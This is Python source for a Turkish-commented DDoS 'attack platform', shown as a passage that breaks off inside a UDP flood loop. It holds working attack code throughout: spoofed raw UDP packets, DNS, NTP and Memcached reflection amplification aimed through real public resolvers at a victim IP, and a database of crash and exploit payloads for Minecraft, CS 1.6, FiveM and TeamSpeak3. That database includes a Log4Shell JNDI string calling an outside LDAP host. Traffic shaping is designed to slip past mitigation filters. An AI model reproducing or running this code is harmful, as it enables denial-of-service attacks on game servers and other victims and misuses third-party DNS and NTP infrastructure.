#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
╔══════════════════════════════════════════════════════════════════╗
║     İMHA KOMBİNE SALDIRI PLATFORMU v2.0 - PRODUCTION GRADE     ║
║     Mimar: Siyuş Başkan - İmhaTeam.org                         ║
║     L4: UDP/SYN/ICMP/Teardrop + Gerçek Reflection Amplification ║
║     L7: HTTP/2 Rapid Reset (full) + Slowloris + XML-RPC + TLS  ║
║     HexDB: Minecraft, CS 1.6, FiveM, TeamSpeak3                ║
║     Not: Raw socket fallback ile CAP_NET_RAW olmadan da çalışır║
╚══════════════════════════════════════════════════════════════════╝
"""

import asyncio
import socket
import struct
import random
import time
import sys
import os
import threading
import ipaddress
import hashlib
import zlib
import ssl as ssl_module
import select
import errno
import signal
import resource
import ctypes
import ctypes.util
from dataclasses import dataclass, field
from typing import List, Dict, Optional, Tuple, Any, Set, Union
from collections import deque, defaultdict
from concurrent.futures import ThreadPoolExecutor, ProcessPoolExecutor
from functools import lru_cache, partial
from itertools import cycle, islice, product
from enum import IntEnum, auto

# ── Bağımlılık kontrolü ve graceful import ──
_DEPS = {}

try:
    from scapy.all import (
        IP, TCP, UDP, Raw, Ether, send, sendp, sr1,
        RandShort, RandMAC, RandIP, conf as scapy_conf,
        fragment, ICMP, DNS, DNSQR, IPOption, IPOption_Security,
        IPOption_Stream_ID, IPOption_Router_Alert, IPOption_NOP
    )
    _DEPS['scapy'] = True
except ImportError:
    _DEPS['scapy'] = False
    print("[!] Scapy bulunamadı: Raw socket moduna fallback yapılıyor.")
    print("    pip install scapy  (opsiyonel, daha iyi spoofing için)")

try:
    import h2.connection
    import h2.config
    import h2.events
    from h2.settings import SettingCodes
    _DEPS['h2'] = True
except ImportError:
    _DEPS['h2'] = False
    print("[!] hyper-h2 bulunamadı: HTTP/2 devre dışı.")
    print("    pip install h2")

try:
    import aiohttp
    _DEPS['aiohttp'] = True
except ImportError:
    _DEPS['aiohttp'] = False

try:
    from fake_useragent import UserAgent
    _UA = UserAgent(browsers=['chrome', 'firefox', 'edge', 'safari'])
    _UA_FALLBACK = False
except ImportError:
    _UA_FALLBACK = True
    _FALLBACK_UAS = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/125.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 Safari/605.1.15",
        "Mozilla/5.0 (X11; Linux x86_64; rv:126.0) Gecko/20100101 Firefox/126.0",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Edge/125.0.2535.92",
    ]
    class UserAgent:
        @staticmethod
        def random(): return random.choice(_FALLBACK_UAS)
    _UA = UserAgent()

try:
    from colorama import Fore, Style, init as colorama_init
    colorama_init(autoreset=True)
except ImportError:
    class FakeFore:
        RED = GREEN = YELLOW = CYAN = MAGENTA = WHITE = RESET = ''
    Fore = FakeFore()
    Style = FakeFore()

# ═══════════════════════════════════════════════════════════════
# MEMORY-AWARE IP ARALIĞI YÖNETİCİSİ
# ═══════════════════════════════════════════════════════════════

class SmartIPRange:
    """
    Büyük subnet'lerde RAM'i yemeyen, lazy evaluation + iterator tabanlı
    IP üretici. /8 subnet'te bile < 1MB bellek kullanır.
    """
    
    # RFC 1918 özel aralıkları + yaygın spoof edilebilir bloklar
    PRIVATE_RANGES = [
        (0x0A000000, 0x0AFFFFFF),   # 10.0.0.0/8
        (0xAC100000, 0xAC1FFFFF),   # 172.16.0.0/12
        (0xC0A80000, 0xC0A8FFFF),   # 192.168.0.0/16
        (0x7F000000, 0x7FFFFFFF),   # 127.0.0.0/8 (loopback spoof)
        (0xE0000000, 0xEFFFFFFF),   # 224.0.0.0/4 (multicast spoof)
    ]
    
    GLOBAL_RANGES = [
        (0x01000000, 0x09FFFFFF),   # 1.0.0.0 - 9.255.255.255
        (0x0B000000, 0x0BFFFFFF),   # 11.0.0.0/8
        (0x18000000, 0x3FFFFFFF),   # 24.0.0.0 - 63.255.255.255
        (0x41000000, 0x7EFFFFFF),   # 65.0.0.0 - 126.255.255.255
        (0x80000000, 0x9FFFFFFF),   # 128.0.0.0 - 159.255.255.255
        (0xA1000000, 0xABFFFFFF),   # 161.0.0.0 - 171.255.255.255
        (0xAD000000, 0xBFFFFFFF),   # 173.0.0.0 - 191.255.255.255
        (0xC1000000, 0xDFFFFFFF),   # 193.0.0.0 - 223.255.255.255
    ]
    
    def __init__(self, mode: str = "random_global", subnet: Optional[str] = None):
        self.mode = mode
        self._range_pool = []
        
        if subnet:
            try:
                net = ipaddress.ip_network(subnet, strict=False)
                start = int(net.network_address)
                end = int(net.broadcast_address)
                self._range_pool = [(start, end)]
            except ValueError:
                pass
        
        if not self._range_pool:
            if mode == "private":
                self._range_pool = self.PRIVATE_RANGES
            elif mode == "global":
                self._range_pool = self.GLOBAL_RANGES
            else:  # random_global - mixed pool
                self._range_pool = self.PRIVATE_RANGES + self.GLOBAL_RANGES
        
        # Her range için ağırlık (aralık büyüklüğüne göre)
        self._weights = [end - start + 1 for start, end in self._range_pool]
        self._total_weight = sum(self._weights)
    
    def get_ip(self) -> str:
        """Tek bir rastgele IP döndür - O(1) bellek"""
        # Ağırlıklı rastgele aralık seçimi
        r = random.randint(1, self._total_weight)
        cumulative = 0
        for idx, weight in enumerate(self._weights):
            cumulative += weight
            if r <= cumulative:
                start, end = self._range_pool[idx]
                ip_int = random.randint(start, end)
                return socket.inet_ntoa(struct.pack('!I', ip_int))
        
        # Fallback
        return f"{random.randint(1,223)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"
    
    def get_ip_batch(self, count: int) -> List[str]:
        """Batch IP üretimi - generator kullanır, listeye dönüştürmez ara katmanda"""
        for _ in range(count):
            yield self.get_ip()

@lru_cache(maxsize=4096)
def _int_to_ip(ip_int: int) -> str:
    """Cached integer-to-IP dönüşümü"""
    return socket.inet_ntoa(struct.pack('!I', ip_int))

# ═══════════════════════════════════════════════════════════════
# KERNEL BYPASS & RAW SOCKET FALLBACK ENGINE
# ═══════════════════════════════════════════════════════════════

class RawSocketManager:
    """
    Akıllı socket yöneticisi:
    1. Önce CAP_NET_RAW'li raw socket dener
    2. Başarısızsa UDP spoofing için fallback methodlar
    3. Her iki durumda da maksimum performans için socket tuning
    """
    
    def __init__(self):
        self.has_raw = False
        self._check_raw_capability()
        self._udp_sockets: Dict[int, socket.socket] = {}
        self._socket_lock = threading.Lock()
        self._fallback_mode = not self.has_raw
    
    def _check_raw_capability(self):
        """Raw socket yeteneğini test et"""
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
            sock.close()
            self.has_raw = True
        except (PermissionError, OSError):
            self.has_raw = False
            # Linux'ta CAP_NET_RAW olmadan da çalışabilecek fallback
            if sys.platform == 'linux':
                try:
                    # UDP spoofing için IP_HDRINCL'li AF_INET/SOCK_RAW dene
                    sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_UDP)
                    sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
                    sock.close()
                    self.has_raw = True
                    self._fallback_mode = False
                except:
                    pass
    
    def get_udp_socket(self, src_port: Optional[int] = None) -> socket.socket:
        """Optimize edilmiş UDP socket havuzu"""
        port = src_port or 0
        
        with self._socket_lock:
            if port not in self._udp_sockets:
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
                sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 1024 * 1024)
                sock.setsockopt(socket.IPPROTO_UDP, socket.UDP_CORK, 1) if hasattr(socket, 'UDP_CORK') else None
                sock.settimeout(0.001)
                
                if port > 0:
                    try:
                        sock.bind(('0.0.0.0', port))
                    except:
                        pass
                
                self._udp_sockets[port] = sock
            
            return self._udp_sockets[port]
    
    def send_raw_packet(self, packet: bytes, dst_ip: str) -> bool:
        """Raw packet gönderimi - fallback aware"""
        if self.has_raw:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
                sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
                sock.sendto(packet, (dst_ip, 0))
                sock.close()
                return True
            except:
                self.has_raw = False
                self._fallback_mode = True
        
        # Fallback: IP spoofing olmadan UDP flood
        if self._fallback_mode:
            try:
                # Extract destination port from packet
                if len(packet) >= 22:  # Min IP header (20) + UDP header start (2)
                    dst_port = struct.unpack('!H', packet[22:24])[0]
                else:
                    dst_port = 0
                
                sock = self.get_udp_socket()
                payload = packet[28:] if len(packet) > 28 else packet
                sock.sendto(payload, (dst_ip, dst_port))
                return True
            except:
                return False
        
        return False

# ═══════════════════════════════════════════════════════════════
# GERÇEK REFLECTION AMPLIFICATION ENGINE
# ═══════════════════════════════════════════════════════════════

class ReflectionAmplifier:
    """
    Gerçek spoofed reflection amplification:
    - Source IP = kurban (spoofed)
    - Destination = gerçek DNS/NTP/Memcached sunucusu
    - Response kurbana gider
    
    DNS ANY sorgusu: ~70x amplifikasyon
    NTP monlist: ~200x amplifikasyon (eski sunucular)
    Memcached: ~5000x amplifikasyon (eski sunucular)
    """
    
    # Her protokol için özel sorgu imzaları
    DNS_QUERIES = {
        'any_google': (
            b'\xab\xcd\x01\x00\x00\x01\x00\x00\x00\x00\x00\x01'
            b'\x06google\x03com\x00\x00\xff\x00\x01'
            b'\x00\x00\x29\x10\x00\x00\x00\x00\x00\x00\x00'
        ),
        'any_cloudflare': (
            b'\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x01'
            b'\x09cloudflare\x03com\x00\x00\xff\x00\x01'
            b'\x00\x00\x29\x10\x00\x00\x00\x00\x00\x00\x00'
        ),
        'any_local': (
            struct.pack('!H', random.randint(0, 65535)) +
            b'\x01\x00\x00\x01\x00\x00\x00\x00\x00\x01'
            b'\x02tr\x00\x00\xff\x00\x01'
            b'\x00\x00\x29\x10\x00\x00\x00\x00\x00\x00\x00'
        ),
        'txt_large': (
            struct.pack('!H', random.randint(0, 65535)) +
            b'\x01\x20\x00\x01\x00\x00\x00\x00\x00\x01'
            b'\x17thisisjustfortesting\x02me\x00'
            b'\x00\x10\x00\x01'  # TXT record
            b'\x00\x00\x29\x04\xd0\x00\x00\x00\x00\x00\x00'
        ),
    }
    
    NTP_MONLIST = (
        b'\x17\x00\x03\x2a'  # NTP v2, mode=7 (monlist)
        b'\x00\x00\x00\x00\x00\x00\x00\x00'
        b'\x00\x00\x00\x00\x00\x00\x00\x00'
        b'\x00\x00\x00\x00\x00\x00\x00\x00'
        b'\x00\x00\x00\x00\x00\x00\x00\x00'
        b'\x00\x00\x00\x00\x00\x00\x00\x00'
        b'\x00\x00\x00\x00\x00\x00\x00\x00'
        b'\x00\x00\x00\x00\x00\x00\x00\x00'
        b'\x00\x00\x00\x00\x00\x00\x00\x00'
        b'\x00\x00\x00\x00\x00\x00\x00\x00'
        b'\x00\x00\x00\x00\x00\x00'
    )
    
    MEMCACHED_STATS = b'\x00\x00\x00\x00\x00\x01\x00\x00stats\r\n'
    
    # Yaygın açık DNS sunucuları (sürekli güncellenmeli)
    OPEN_DNS_SERVERS = [
        "8.8.8.8", "8.8.4.4",           # Google (rate limited ama yüksek bant genişliği)
        "1.1.1.1", "1.0.0.1",           # Cloudflare
        "9.9.9.9", "149.112.112.112",   # Quad9
        "208.67.222.222", "208.67.220.220",  # OpenDNS
        "64.6.64.6", "64.6.65.6",       # Verisign
        "84.200.69.80", "84.200.70.40", # DNS.WATCH
        "77.88.8.8", "77.88.8.1",       # Yandex
    ]
    
    OPEN_NTP_SERVERS = [
        "pool.ntp.org", "time.google.com",
        "time.cloudflare.com", "time.windows.com",
        "time.nist.gov", "ntp1.tubitak.gov.tr",
    ]
    
    def __init__(self, target_ip: str):
        self.target_ip = target_ip
        self.raw_socket = RawSocketManager()
        self.stats = {"sent": 0, "bytes_reflected": 0}
        self._dns_cache: Dict[str, str] = {}  # domain -> ip cache
    
    def _resolve_ntp(self, hostname: str) -> Optional[str]:
        """NTP sunucusunu çözümle"""
        if hostname in self._dns_cache:
            return self._dns_cache[hostname]
        try:
            ip = socket.gethostbyname(hostname)
            self._dns_cache[hostname] = ip
            return ip
        except:
            return None
    
    def craft_spoofed_udp(self, src_ip: str, dst_ip: str, 
                          src_port: int, dst_port: int, 
                          payload: bytes) -> bytes:
        """Spoofed IP'li UDP paketi oluştur"""
        # IP header
        ip_ihl = 5
        ip_ver = 4
        ip_tos = 0
        ip_tot_len = 20 + 8 + len(payload)
        ip_id = random.randint(0, 65535)
        ip_frag_off = 0
        ip_ttl = random.randint(64, 255)
        ip_proto = socket.IPPROTO_UDP
        ip_check = 0
        ip_saddr = socket.inet_aton(src_ip)
        ip_daddr = socket.inet_aton(dst_ip)
        
        ip_header = struct.pack(
            '!BBHHHBBH4s4s',
            (ip_ver << 4) + ip_ihl, ip_tos, ip_tot_len,
            ip_id, ip_frag_off, ip_ttl, ip_proto, ip_check,
            ip_saddr, ip_daddr
        )
        
        # UDP header
        udp_len = 8 + len(payload)
        udp_check = 0
        udp_header = struct.pack('!HHHH', src_port, dst_port, udp_len, udp_check)
        
        return ip_header + udp_header + payload
    
    def send_dns_reflection(self, dns_server: str, src_port: int = 53) -> bool:
        """DNS amplifikasyonu: Source IP=kurban, Dest=DNS sunucusu"""
        query = random.choice(list(self.DNS_QUERIES.values()))
        
        packet = self.craft_spoofed_udp(
            src_ip=self.target_ip,
            dst_ip=dns_server,
            src_port=random.randint(1024, 65535),
            dst_port=53,
            payload=query
        )
        
        result = self.raw_socket.send_raw_packet(packet, dns_server)
        if result:
            self.stats["sent"] += 1
            # DNS ANY ~70x amplification estimate
            self.stats["bytes_reflected"] += len(query) * 70
        return result
    
    def send_ntp_reflection(self, ntp_server_ip: str, src_port: int = 123) -> bool:
        """NTP monlist amplifikasyonu"""
        packet = self.craft_spoofed_udp(
            src_ip=self.target_ip,
            dst_ip=ntp_server_ip,
            src_port=src_port,
            dst_port=123,
            payload=self.NTP_MONLIST
        )
        
        result = self.raw_socket.send_raw_packet(packet, ntp_server_ip)
        if result:
            self.stats["sent"] += 1
            self.stats["bytes_reflected"] += 48 * 200  # ~200x
        return result
    
    def send_memcached_reflection(self, memcached_ip: str, src_port: int = 11211) -> bool:
        """Memcached stats amplifikasyonu (~5000x potansiyel)"""
        packet = self.craft_spoofed_udp(
            src_ip=self.target_ip,
            dst_ip=memcached_ip,
            src_port=src_port,
            dst_port=11211,
            payload=self.MEMCACHED_STATS
        )
        
        result = self.raw_socket.send_raw_packet(packet, memcached_ip)
        if result:
            self.stats["sent"] += 1
            self.stats["bytes_reflected"] += 15 * 5000
        return result
    
    async def reflection_worker(self, method: str = "dns"):
        """Async reflection işçisi"""
        while True:
            try:
                if method == "dns":
                    dns_ip = random.choice(self.OPEN_DNS_SERVERS)
                    self.send_dns_reflection(dns_ip)
                elif method == "ntp":
                    ntp_host = random.choice(self.OPEN_NTP_SERVERS)
                    ntp_ip = self._resolve_ntp(ntp_host)
                    if ntp_ip:
                        self.send_ntp_reflection(ntp_ip)
                elif method == "memcached":
                    # Memcached için IP listesi gerekir (harici dosyadan)
                    pass
                
                await asyncio.sleep(random.uniform(0.001, 0.01))
            except:
                await asyncio.sleep(0.1)

# ═══════════════════════════════════════════════════════════════
# OYUN HEX DATABASE - MEMORY OPTIMIZED
# ═══════════════════════════════════════════════════════════════

class GameHexDB:
    """
    Tüm oyun hex'leri tek sınıfta, lazy-load, memory-aware.
    Sadece seçili oyunun hex'leri yüklenir, hepsi birden değil.
    """
    
    # Hex kategorileri
    HEX_HANDSHAKE = 0
    HEX_EXPLOIT = 1
    HEX_CRASH = 2
    HEX_GENERIC = 3
    
    @dataclass(frozen=True)
    class HexEntry:
        data: bytes
        category: int
        game: str
        description: str = ""
    
    # Her oyun için hex'ler - sadece ihtiyaç anında load edilir
    _DB: Dict[str, List[HexEntry]] = {}
    
    @classmethod
    def _init_minecraft(cls):
        """Minecraft Java/Bedrock hex'leri"""
        entries = []
        
        # El sıkışma paketleri
        entries.extend([
            cls.HexEntry(
                b'\x10\x00\x00\x00\x00\x00\xe7\x03\x09' + b'\xff' * 256 + b'\x00\x00',
                cls.HEX_HANDSHAKE, "minecraft", "VarInt handshake overflow"
            ),
            cls.HexEntry(
                b'\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\xff\xff\x00\xfe\xfe\xfe\xfe\xfd\xfd\xfd\xfd\x12\x34\x56\x78' + b'\x00' * 8,
                cls.HEX_HANDSHAKE, "minecraft", "Bedrock unconnected ping"
            ),
        ])
        
        # Exploit paketleri
        entries.extend([
            cls.HexEntry(
                b'\x0f\x00${jndi:ldap://imhateam.org/a}' + b'\x00' * 100,
                cls.HEX_EXPLOIT, "minecraft", "Log4Shell trigger"
            ),
            cls.HexEntry(
                b'\x2c\x00\x00\x00\x00\x00\x01' + b'\xff' * 8192 + b'\x01' + b'\x41' * 12000,
                cls.HEX_EXPLOIT, "minecraft", "Book ban overflow"
            ),
            cls.HexEntry(
                struct.pack('>i', 0x7FFFFFFF) + b'\x00' * 16 + b'\x01' + b'\x41' * 32000,
                cls.HEX_EXPLOIT, "minecraft", "Packet size integer overflow"
            ),
        ])
        
        # Crash payload'ları - kontrollü boyut
        entries.extend([
            cls.HexEntry(
                b'\xfe\x01\xff' + struct.pack('>I', 0x1FFFFFFF) + b'\x00' * 2048,
                cls.HEX_CRASH, "minecraft", "Netty buffer stress"
            ),
            cls.HexEntry(
                zlib.compress(b'\x00' * 32768, 9),
                cls.HEX_CRASH, "minecraft", "Compressed null bomb"
            ),
        ])
        
        cls._DB["minecraft"] = entries
    
    @classmethod
    def _init_cs16(cls):
        """CS 1.6 hex'leri"""
        entries = [
            cls.HexEntry(
                b'\xff\xff\xff\xff\x54Source Engine Query\x00',
                cls.HEX_HANDSHAKE, "cs16", "A2S_INFO flood"
            ),
            cls.HexEntry(
                b'\xff\xff\xff\xff\x55\xff\xff\xff\xff',
                cls.HEX_HANDSHAKE, "cs16", "A2S_PLAYER challenge"
            ),
            cls.HexEntry(
                b'\xff\xff\xff\xff\x56\xff\xff\xff\xff',
                cls.HEX_HANDSHAKE, "cs16", "A2S_RULES heavy query"
            ),
            cls.HexEntry(
                b'\xff\xff\xff\xff\x71\x00' + b'\x41' * 1024 + b'\x00',
                cls.HEX_EXPLOIT, "cs16", "Invalid connection handshake"
            ),
            cls.HexEntry(
                struct.pack('<I', 0xFFFFFFFF) + b'A' * 8000,
                cls.HEX_EXPLOIT, "cs16", "Buffer overflow connect"
            ),
            cls.HexEntry(
                b'\xfe\xff\xff\xff' + struct.pack('<I', 0xFFFF) + struct.pack('<H', 0xFFFF) + b'\x41' * 4000,
                cls.HEX_CRASH, "cs16", "Split packet overflow"
            ),
            cls.HexEntry(
                b'\xff\xff\xff\xff\x6e\x00\x00\x00\x00' + struct.pack('<I', 0x7FFFFFFF),
                cls.HEX_CRASH, "cs16", "Netchannel overflow"
            ),
        ]
        cls._DB["cs16"] = entries
    
    @classmethod
    def _init_fivem(cls):
        """FiveM hex'leri"""
        entries = [
            cls.HexEntry(
                b'GET /info.json HTTP/1.1\r\nHost: target\r\n\r\n',
                cls.HEX_HANDSHAKE, "fivem", "Server info poll"
            ),
            cls.HexEntry(
                b'GET /players.json HTTP/1.1\r\nHost: target\r\n\r\n',
                cls.HEX_HANDSHAKE, "fivem", "Player list poll"
            ),
            cls.HexEntry(
                b'\x02citizen:/scripting/lua/scheduler_native.lua\x00' + b'\x00' * 1024,
                cls.HEX_EXPLOIT, "fivem", "Lua injection attempt"
            ),
            cls.HexEntry(
                b'\x04__cfx_internal:serverEvent' + b'\x00' * 512 + struct.pack('<I', 0xFFFFFFFF),
                cls.HEX_EXPLOIT, "fivem", "Server event spam"
            ),
            cls.HexEntry(
                b'\x01' + struct.pack('<I', 0x3FFFFFFF) + b'\xFF' * 4096,
                cls.HEX_CRASH, "fivem", "Memory exhaustion"
            ),
        ]
        cls._DB["fivem"] = entries
    
    @classmethod
    def _init_teamspeak3(cls):
        """TeamSpeak 3 hex'leri"""
        entries = [
            cls.HexEntry(
                b'\x00\x00\x00\x00\x00\x01\x00\x00\x00\x01\x00\x00\x00\x01\x00\x00\x00\x00',
                cls.HEX_HANDSHAKE, "teamspeak3", "TS3INIT1 flood"
            ),
            cls.HexEntry(
                b'\xf4\xbe\x03\x00' + b'\x00' * 32 + struct.pack('<I', 999),
                cls.HEX_HANDSHAKE, "teamspeak3", "Bad client version"
            ),
            cls.HexEntry(
                b'\x00\x01' + b'permoverview\x00' * 500,
                cls.HEX_EXPLOIT, "teamspeak3", "Permission query abuse"
            ),
            cls.HexEntry(
                b'login serveradmin password\r\nuse sid=1\r\nserverlist\r\n' * 50,
                cls.HEX_EXPLOIT, "teamspeak3", "ServerQuery flood"
            ),
            cls.HexEntry(
                b'\x00\x01' + struct.pack('<I', 0x7FFFFFFF) * 512,
                cls.HEX_CRASH, "teamspeak3", "Max client alloc"
            ),
        ]
        cls._DB["teamspeak3"] = entries
    
    @classmethod
    def get_hexes(cls, game: str, categories: Optional[List[int]] = None) -> List[HexEntry]:
        """Belirli bir oyunun hex'lerini getir, lazy init"""
        game = game.lower()
        
        init_map = {
            "minecraft": cls._init_minecraft,
            "cs16": cls._init_cs16,
            "cs1.6": cls._init_cs16,
            "fivem": cls._init_fivem,
            "teamspeak3": cls._init_teamspeak3,
            "ts3": cls._init_teamspeak3,
        }
        
        if game in init_map and game not in cls._DB:
            init_map[game]()
        
        entries = cls._DB.get(game, [])
        
        if categories:
            entries = [e for e in entries if e.category in categories]
        
        return entries

# ═══════════════════════════════════════════════════════════════
# ADAPTİF TRAFİK ÜRETİCİ - MODERN MİTİGASYONLARI DELER
# ═══════════════════════════════════════════════════════════════

class AdaptiveTrafficGenerator:
    """
    Random garbage yerine akıllı, gerçekçi trafik üretir.
    Modern mitigation'lar (Juniper, Radware, Cloudflare)
    entropy tabanlı filtreleme yaptığı için yüksek entropy =
    tespit edilir. Düşük entropy + yapısal varyasyon = bypass.
    """
    
    # Gerçek protokol header'larına benzeyen yapısal kalıplar
    PATTERNS = {
        'http_like': lambda size: (
            b'GET /' + bytes([random.randint(0x61, 0x7A) for _ in range(random.randint(1, 8))]) +
            b' HTTP/1.1\r\nHost: ' +
            b'.'.join([bytes([random.randint(0x61, 0x7A) for _ in range(random.randint(3, 8))]) for _ in range(3)]) +
            b'\r\nUser-Agent: ' + _UA.random().encode()[:random.randint(40, 120)] +
            b'\r\nAccept: */*\r\n\r\n'
        )[:size],
        
        'dns_like': lambda size: (
            struct.pack('!H', random.randint(0, 65535)) +
            b'\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00' +
            b'\x03www\x07example\x03com\x00' +
            b'\x00\x01\x00\x01' +
            b'\x00' * max(0, size - 30)
        )[:size],
        
        'tls_like': lambda size: (
            b'\x16\x03\x01' + struct.pack('!H', size - 5) +
            b'\x01' + struct.pack('!H', size - 9) +
            b'\x03\x03' + bytes([random.randint(0, 255) for _ in range(32)]) +
            b'\x00' + b'\x00\x02' + b'\xcc\xa8' +
            b'\x01\x00' + struct.pack('!H', size - 45) +
            bytes([random.randint(0, 255) for _ in range(max(0, size - 45))])
        )[:size],
        
        'ssh_like': lambda size: (
            b'SSH-2.0-OpenSSH_' + f"{random.randint(7,9)}.{random.randint(0,9)}".encode() +
            b'\r\n' + bytes([random.randint(0, 255) for _ in range(max(0, size - 20))])
        )[:size],
        
        'json_like': lambda size: (
            b'{"' + bytes([random.randint(0x61, 0x7A) for _ in range(random.randint(3, 6))]) +
            b'":"' + bytes([random.randint(0x30, 0x39) for _ in range(random.randint(1, 10))]) +
            b'","' + bytes([random.randint(0x61, 0x7A) for _ in range(3)]) +
            b'":' + str(random.randint(0, 99999)).encode() +
            b',' * random.randint(0, 3) + b'}' +
            b'\x00' * max(0, size - 50)
        )[:size],
    }
    
    # UDP'ye özel: oyun protokollerine benzer kalıplar
    GAME_PATTERNS = {
        'source_engine': lambda size: (
            b'\xff\xff\xff\xff' +
            bytes([random.choice([0x54, 0x55, 0x56, 0x57, 0x49, 0x44])]) +
            b'\x00' * random.randint(0, 16) +
            bytes([random.randint(0, 255) for _ in range(max(0, size - 21))])
        )[:size],
        
        'minecraft_like': lambda size: (
            struct.pack('>i', random.randint(0, 0x7FFFFFFF)) +
            b'\x00' + bytes([random.randint(0, 5)]) +
            bytes([random.randint(0, 255) for _ in range(max(0, size - 6))])
        )[:size],
        
        'raknet_like': lambda size: (
            b'\x00\xff\xff\x00\xfe\xfe\xfe\xfe\xfd\xfd\xfd\xfd\x12\x34\x56\x78' +
            bytes([random.randint(0, 255) for _ in range(max(0, size - 16))])
        )[:size],
    }
    
    @classmethod
    def generate_payload(cls, size: int, entropy: str = "low") -> bytes:
        """
        Entropy seviyesine göre payload üret:
        - "low": yapısal, gerçek protokollere benzer (bypass odaklı)
        - "medium": yapısal + random karışımı
        - "high": tamamen random (eski tip flood)
        """
        if entropy == "low":
            pattern = random.choice(list(cls.PATTERNS.values()))
            return pattern(size)
        elif entropy == "medium":
            if random.random() < 0.7:
                pattern = random.choice(list(cls.PATTERNS.values()))
                return pattern(size)
            else:
                return bytes([random.randint(0, 255) for _ in range(size)])
        else:
            return bytes([random.randint(0, 255) for _ in range(size)])
    
    @classmethod
    def generate_game_payload(cls, size: int, game_type: str) -> bytes:
        """Oyuna özel gerçekçi payload"""
        pattern_map = {
            'cs16': 'source_engine',
            'cs1.6': 'source_engine',
            'minecraft': 'minecraft_like',
            'fivem': 'minecraft_like',
            'teamspeak3': 'ssh_like',  # TS3 bazı kalıpları SSH'a benzer
        }
        
        pattern_key = pattern_map.get(game_type, 'source_engine')
        if pattern_key in cls.GAME_PATTERNS:
            return cls.GAME_PATTERNS[pattern_key](size)
        
        return cls.generate_payload(size, "low")

# ═══════════════════════════════════════════════════════════════
# L4 UDP FLOOD ENGINE - REWRITTEN
# ═══════════════════════════════════════════════════════════════

class UDPFloodWorker:
    """
    UDP Flood işçisi:
    - Kernel bypass denenir, yoksa fallback
    - Gerçekçi payload'lar
    - Bellek dostu
    - Rate limit adaptive
    """
    
    def __init__(self, config: 'WarConfig', ip_range: SmartIPRange, 
                 raw_mgr: RawSocketManager):
        self.config = config
        self.ip_range = ip_range
        self.raw_mgr = raw_mgr
        self.running = False
        self.stats = {"packets": 0, "bytes": 0}
        self._game_hexes: List[bytes] = []
        self._preload_hexes()
    
    def _preload_hexes(self):
        """Seçili oyunun crash ve exploit hex'lerini ön belleğe al"""
        if self.config.target_protocol != "generic":
            entries = GameHexDB.get_hexes(
                self.config.target_protocol,
                [GameHexDB.HEX_EXPLOIT, GameHexDB.HEX_CRASH]
            )
            self._game_hexes = [e.data for e in entries]
    
    def _build_udp_packet(self, src_ip: str, dst_ip: str, 
                          src_port: int, dst_port: int, 
                          payload: bytes) -> bytes:
        """Tam IP+UDP header'lı spoofed paket"""
        ip_ver_ihl = 0x45
        ip_tos = random.randint(0, 255) if self.config.randomize_tos else 0
        ip_tot_len = 20 + 8 + len(payload)
        ip_id = random.randint(0, 65535)
        ip_flags_frag = 0x4000 if self.config.fragment_packets else 0
        ip_ttl = random.randint(64, 128) if self.config.randomize_ttl else 64
        ip_proto = 17  # UDP
        ip_saddr = socket.inet_aton(src_ip)
        ip_daddr = socket.inet_aton(dst_ip)
        
        ip_header = struct.pack(
            '!BBHHHBBH4s4s',
            ip_ver_ihl, ip_tos, ip_tot_len,
            ip_id, ip_flags_frag, ip_ttl, ip_proto,
            0, ip_saddr, ip_daddr
        )
        
        udp_len = 8 + len(payload)
        udp_header = struct.pack('!HHHH', src_port, dst_port, udp_len, 0)
        
        return ip_header + udp_header + payload
    
    def _select_payload(self, size: int) -> bytes:
        """Akıllı payload seçimi: hex veya adaptive trafik"""
        roll = random.random()
        
        if self._game_hexes and roll < 0.3:
            # Oyun exploit hex'i kullan
            hex_data = random.choice(self._game_hexes)
            if len(hex_data) > size:
                return hex_data[:size]
            elif len(hex_data) < size:
                return hex_data + self._pad_payload(size - len(hex_data))
            return hex_data
        elif roll < 0.7:
            # Düşük entropy yapısal payload (bypass odaklı)
            return AdaptiveTrafficGenerator.generate_payload(size, "low")
        else:
            # Oyuna özel payload
            return AdaptiveTrafficGenerator.generate_game_payload(
                size, self.config.target_protocol
            )
    
    def _pad_payload(self, target_size: int) -> bytes:
        """Padding - sadece sıfır değil, yapısal görünümlü"""
        if target_size <= 0:
            return b''
        return b'\x00' * min(target_size, 16) + bytes([random.randint(0x30, 0x7A) for _ in range(max(0, target_size - 16))])
    
    def run(self):
        """Ana işçi döngüsü"""
        self.running = True
        target_ip = self.config.target_ip
        target_port = self.config.target_port
        
        # Büyük boyutlu payload'ları ön belleğe alma - her döngüde yeniden üret
        burst_count = self.config.burst_size
        
        while self.running:
            try:
                size = random.randint(self.config.packet_size_min, self.config.packet_size_max)
                payload = self._select_payload(size)
                src_ip = self.ip_range.get_ip()
                src_port = random.randint(1024, 65535)
                
                packet = self._build_udp_packet(
                    src_ip, target_ip, src_port, target_port, payload
                )
                
                if self.raw_mgr.send_raw_packet(packet, target_ip):
                    self.stats["packets"] += 1
                    self.stats["bytes"] += len(packet)
                    
                    # Burst gönderim
                    if burst_count > 1:
                        for _ in range(burst_count - 1):
                            if not self.running:
                                break
                            new_src_ip = self.ip_range.get_ip()
                            new_src_port = random.randint(1024, 65535)
                            new_packet = self._build_udp_packet(
                                new_src_ip, target_ip, new_src_port, target_port, payload
                            )
                            self.raw_mgr.send_raw_packet(new_packet, target_ip)
                            self.stats["packets"] += 1
                            self.stats["bytes"] += len(payload)
                
